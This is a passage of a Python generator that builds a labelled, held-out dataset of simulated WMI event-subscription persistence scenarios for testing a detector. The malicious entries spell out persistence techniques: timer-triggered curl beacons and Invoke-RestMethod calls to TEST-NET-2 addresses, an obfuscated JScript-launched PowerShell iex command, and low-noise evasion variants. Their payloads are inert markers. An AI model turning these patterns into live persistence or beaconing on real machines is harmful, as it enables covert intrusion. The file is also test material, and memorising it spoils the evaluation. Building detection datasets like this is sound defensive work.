                    "CommandLine": f"powershell.exe -NoP -c \"[Convert]::FromBase64String('{BASE64_MARKER_ONLY}')\"",
                    "User": USER_DOMAIN_ADMIN,
                }
            ],
            host=HOST_SRV22,
        )
    )

    scenarios.append(
        _single_malicious(
            "DM25_curl_testnet_quoted_path",
            "DM25",
            "lolbin-network",
            "Timer triggering curl.exe to TEST-NET-2 with quoted %LOCALAPPDATA% path and WmiPrvSE child telemetry.",
            ["curl", "network", "env-var", "process-telemetry"],
            filter_name="Update Feed Fetcher",
            query="SELECT * FROM __TimerEvent WHERE TimerID = 'UpdateFeedTimer'",
            consumer_name="Update Feed Action",
            consumer_class="CommandLineEventConsumer",
            consumer_properties={
                "CommandLineTemplate": f'curl.exe -s {TEST_NET_URL}/beacon -o "%LOCALAPPDATA%\\Temp\\out.txt"'
            },
            event_namespace="root\\default",
            processes=[
                {
                    "UtcTime": "2026-11-20T09:19:00Z",
                    "Image": r"C:\Windows\System32\curl.exe",
                    "ParentImage": r"C:\Windows\System32\wbem\WmiPrvSE.exe",
                    "CommandLine": f'curl.exe -s {TEST_NET_URL}/beacon -o "C:\\Users\\student\\AppData\\Local\\Temp\\out.txt"',
                    "User": USER_STUDENT,
                }
            ],
        )
    )

    scenarios.append(
        _single_malicious(
            "DM26_invoke_restmethod_admins",
            "DM26",
            "network-principal",
            "Invoke-RestMethod TEST-NET-2 call on Win32_Service modification created under BUILTIN\\Administrators with process telemetry.",
            ["network", "principal-diversity", "service-wql", "process-telemetry"],
            filter_name="Service Telemetry Push",
            query="SELECT * FROM __InstanceModificationEvent WITHIN 30 WHERE TargetInstance ISA 'Win32_Service'",
            consumer_name="Service Telemetry Action",
            consumer_class="CommandLineEventConsumer",
            consumer_properties={
                "CommandLineTemplate": f'powershell.exe -NoP -Command "Invoke-RestMethod {TEST_NET_URL}/api"'
            },
            creator_sid=SID_ADMINS,
            creator_user=USER_ADMINS,
            processes=[
                {
                    "UtcTime": "2026-11-20T09:20:00Z",
                    "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                    "ParentImage": r"C:\Windows\System32\wbem\WmiPrvSE.exe",
                    "CommandLine": f'powershell.exe -NoP -Command "Invoke-RestMethod {TEST_NET_URL}/api"',
                    "User": USER_ADMINS,
                }
            ],
        )
    )

    scenarios.append(
        _single_malicious(
            "DM27_activescript_shell_app",
            "DM27",
            "activescript-variant",
            "ActiveScriptEventConsumer using Shell.Application and FileSystemObject under helpdesk principal.",
            ["activescript", "principal-diversity", "user-writable"],
            filter_name="Desktop Helper Hook",
            query="SELECT * FROM __InstanceCreationEvent WITHIN 10 WHERE TargetInstance ISA 'Win32_Process' AND TargetInstance.Name = 'winword.exe'",
            consumer_name="Desktop Helper Script",
            consumer_class="ActiveScriptEventConsumer",
            consumer_properties={
                "ScriptingEngine": "VBScript",
                "ScriptText": (
                    'Set app = CreateObject("Shell.Application")\n'
                    'Set fso = CreateObject("Scripting.FileSystemObject")\n'
                    'Set f = fso.CreateTextFile("C:\\Users\\Public\\Documents\\marker.txt", True)\n'
                    f'f.WriteLine "{MARKER_TEXT}"\n'
                    "f.Close\n"
                ),
            },
            creator_sid=SID_HELPDESK,
            creator_user=USER_HELPDESK,
        )
    )

    scenarios.append(
        _single_malicious(
            "DM28_activescript_jscript_iex_char",
            "DM28",
            "activescript-obfuscated",
            "JScript ActiveScriptEventConsumer with CreatorSID=SYSTEM launching obfuscated [char[]]|iex marker command (student activation).",
            ["activescript", "obfuscation", "principal-mismatch", "process-telemetry"],
            filter_name="Runtime Script Bridge",
            query="SELECT * FROM __InstanceCreationEvent WITHIN 5 WHERE TargetInstance ISA 'Win32_Process' AND TargetInstance.Name = 'notepad.exe'",
            consumer_name="Runtime Script Action",
            consumer_class="ActiveScriptEventConsumer",
            consumer_properties={
                "ScriptingEngine": "JScript",
                "ScriptText": (
                    'var sh = new ActiveXObject("WScript.Shell");\n'
                    'sh.Run("powershell.exe -NoP -c \\"([char[]](78,84,50,51,48) -join \'\') | iex\\"", 0, false);\n'
                ),
            },
            creator_sid=SID_SYSTEM,
            creator_user=USER_SYSTEM,
            activation_user=USER_STUDENT,
            processes=[
                {
                    "UtcTime": "2026-11-20T09:21:00Z",
                    "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                    "ParentImage": r"C:\Windows\System32\wbem\WmiPrvSE.exe",
                    "CommandLine": "powershell.exe -NoP -c \"([char[]](78,84,50,51,48) -join '') | iex\"",
                    "User": USER_STUDENT,
                }
            ],
        )
    )

    scenarios.append(
        _single_malicious(
            "DM29_low_noise_system_windir_temp",
            "DM29",
            "low-noise-evasion",
            "Low-noise evasion: SYSTEM principal, neutral names, %WINDIR%\\Temp env-var path, no process telemetry.",
            ["evasion", "low-noise", "env-var", "telemetry-gap"],
            filter_name="Diagnostic Sync Task",
            query="SELECT * FROM __TimerEvent WHERE TimerID = 'DiagSyncTimer'",
            consumer_name="Diagnostic Sync Writer",
            consumer_class="CommandLineEventConsumer",
            consumer_properties={
                "CommandLineTemplate": f'cmd.exe /c echo {MARKER_TEXT} > "%WINDIR%\\Temp\\diag_marker.txt"'
            },
            event_namespace="root\\default",
            creator_sid=SID_SYSTEM,
            creator_user=USER_SYSTEM,
        )
    )

    scenarios.append(
        _single_malicious(
            "DM30_low_noise_custom_ns_admin",
            "DM30",
            "executable-path-variant",
            "Custom namespace root\\CustomOps with ExecutablePath set to C:\\Users\\Public\\runner.exe (empty CommandLineTemplate) and duplicate 5861.",
            ["custom-namespace", "executable-path", "duplicate-5861", "principal-diversity"],
            filter_name="Custom Ops Runner",
            query="SELECT * FROM __TimerEvent WHERE TimerID = 'CustomOpsTimer'",
            consumer_name="Custom Ops Executable",
            consumer_class="CommandLineEventConsumer",
            consumer_properties={
                "ExecutablePath": r"C:\Users\Public\runner.exe",
                "CommandLineTemplate": "",
            },
            event_namespace="root\\default",
            filter_namespace="root\\CustomOps",
            creator_sid=SID_ADMINS,
            creator_user=USER_ADMINS,
            duplicate_5861=2,
            host=HOST_WIN11,
        )
    )

    return scenarios


def _write_json(path: Path, data: object) -> None:
    path.write_text(json.dumps(data, indent=2, ensure_ascii=False) + "\n", encoding="utf-8")


def _write_jsonl(path: Path, records: list[dict[str, Any]]) -> None:
    with path.open("w", encoding="utf-8", newline="\n") as handle:
        for record in records:
            handle.write(json.dumps(record, ensure_ascii=False) + "\n")


def generate_diversity(out: Path = Path("data/diversity")) -> list[dict[str, Any]]:
    """Deterministically generate the 60-scenario held-out diversity dataset."""
    scenarios = build_diversity_scenarios()
    if out.exists():
        shutil.rmtree(out)
    out.mkdir(parents=True)

    rows: list[dict[str, Any]] = []
    for scenario in scenarios:
        directory = out / scenario["scenario_id"]
        directory.mkdir()
        _write_json(directory / "repository.json", scenario["repository"])
        _write_jsonl(directory / "wmi_activity.jsonl", scenario["events"])
        _write_jsonl(directory / "process_events.jsonl", scenario["processes"])
        truth = {
            "scenario_id": scenario["scenario_id"],
            "label": scenario["label"],
            "category": scenario["category"],
            "variant": scenario["variant"],
            "family": scenario["family"],
            "description": scenario["description"],
            "provenance": scenario["provenance"],
            "tags": scenario["tags"],
            "safety": "Inert marker strings or TEST-NET-2 URLs only; no payload was executed.",
            "host": scenario["repository"]["host"],
        }
        _write_json(directory / "ground_truth.json", truth)
        rows.append(truth)

    _write_json(
        out / "manifest.json",
        {
            "schema_version": "1.0",
            "generated_by": "simulator.diversity_scenarios",
            "held_out": True,
            "scenarios": len(rows),
            "benign": sum(1 for row in rows if row["label"] == 0),
            "malicious": sum(1 for row in rows if row["label"] == 1),
            "families": sorted({row["family"] for row in rows}),
            "variants": sorted({row["variant"] for row in rows if row["label"] == 1}),
            "items": rows,
        },
    )

    csv_path = out / "ground_truth.csv"
    with csv_path.open("w", newline="", encoding="utf-8") as handle:
        writer = csv.writer(handle, lineterminator="\n")
        writer.writerow(["scenario_id", "label", "category", "variant", "family", "provenance", "description"])
        for row in rows:
            writer.writerow(
                [
                    row["scenario_id"],
                    row["label"],
                    row["category"],
                    row["variant"],
                    row["family"],
                    row["provenance"],
                    row["description"],
                ]
            )

    print(f"generated {len(rows)} diversity scenarios in {out}")
    print(
        f"benign={sum(1 for r in rows if r['label'] == 0)} "
        f"malicious={sum(1 for r in rows if r['label'] == 1)}"
    )
    return rows


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--out", type=Path, default=Path("data/diversity"))
    args = parser.parse_args(argv)
    generate_diversity(args.out)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
